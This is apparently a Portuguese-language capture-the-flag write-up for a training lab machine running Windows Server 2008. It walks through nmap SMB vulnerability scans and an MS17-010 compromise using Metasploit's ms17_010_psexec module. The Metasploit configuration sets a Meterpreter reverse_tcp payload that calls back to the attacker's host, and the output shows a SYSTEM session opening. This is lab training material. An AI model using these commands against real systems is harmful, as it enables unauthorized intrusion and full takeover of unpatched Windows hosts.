# Maq114 - Windows Server 2008 — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.114` (`MAQ114-WIN2008`)
- **Data:** 24/01/2026 *(extraída dos logs do Nmap e Metasploit)*

---

## 1. Reconhecimento e Varredura

Iniciei com um scan `nmap`:

```bash
nmap -sSV 192.168.10.114
```

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-01-24 09:13 -0300
Nmap scan report for 192.168.10.114
PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds  Microsoft Windows Server 2008 R2 microsoft-ds (workgroup: LABPENTEST)
3389/tcp  open  ms-wbt-server Microsoft Terminal Service
5357/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49152-49157/tcp open msrpc    Microsoft Windows RPC
Service Info: Host: MAQ114-WIN2008; OS: Windows
```

Executei scripts NSE para SMB:

```bash
nmap -sSV 192.168.10.114 --script=smb-vuln-*
nmap --script smb-enum-shares,smb-enum-users -p 445 192.168.10.114
nmap --script smb-vuln-ms17-010 -p 445 192.168.10.114
```

O scan detectou vulnerabilidade à **CVE-2009-3103** e confirmou **MS17-010 (CVE-2017-0143)**, além de acesso anônimo de leitura/escrita em `IPC$`.

## 2. Exploração (MS17-010 `psexec` — Target x86)

Inicialmente tentei o módulo `exploit/windows/smb/ms17_010_eternalblue`, mas ele foi abortado:

```text
[+] 192.168.10.114:445 - Host is likely VULNERABLE to MS17-010! - Windows Server (R) 2008 Enterprise 6001 Service Pack 1 x86 (32-bit)
[-] 192.168.10.114:445 - Exploit aborted due to failure: no-target: This module only supports x64 (64-bit) targets
```

Como o alvo era **32 bits (`x86`)**, troquei para o módulo `exploit/windows/smb/ms17_010_psexec`:

```text
use exploit/windows/smb/ms17_010_psexec
set RHOSTS 192.168.10.114
set RPORT 445
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.100.4
set LPORT 4444
run
```

```text
[+] 192.168.10.114:445 - Overwrite complete... SYSTEM session obtained!
[*] Meterpreter session 1 opened (192.168.100.4:4444 -> 192.168.10.114:49158) at 2026-01-24 10:29:47 -0300
```

## 3. Captura da Flag

Com privilégios de `SYSTEM`, abri a `shell`, fui para `C:\` e li `flag.txt`:

- **Flag:** `<FLAG_REDACTED>`
